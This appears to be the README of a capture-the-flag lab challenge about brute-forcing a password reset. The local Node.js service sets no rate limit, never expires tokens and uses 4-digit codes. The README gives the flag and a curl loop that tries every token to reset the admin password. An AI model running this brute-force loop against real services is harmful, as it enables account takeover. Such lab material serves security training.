# Password Reset Exhaustion — Easy (No Limit, Non-Expiring)
**Port:** 10201 | **Stack:** Node.js

## Objective
No limit on reset requests. Tokens never expire. 4-digit numeric token = 10,000 combinations.
Flag: `FLAG{reset_exhaustion_easy_ok}`

## Curl Hints
```bash
curl -X POST http://localhost:10201/forgot -d "email=admin@lab.local"
# check server console for token, then brute:
for t in $(seq -w 0 9999); do
  r=$(curl -s -X POST http://localhost:10201/reset -d "token=$t&newpass=hacked")
  echo "$r" | grep -q FLAG && echo "HIT: $t" && break
done
```
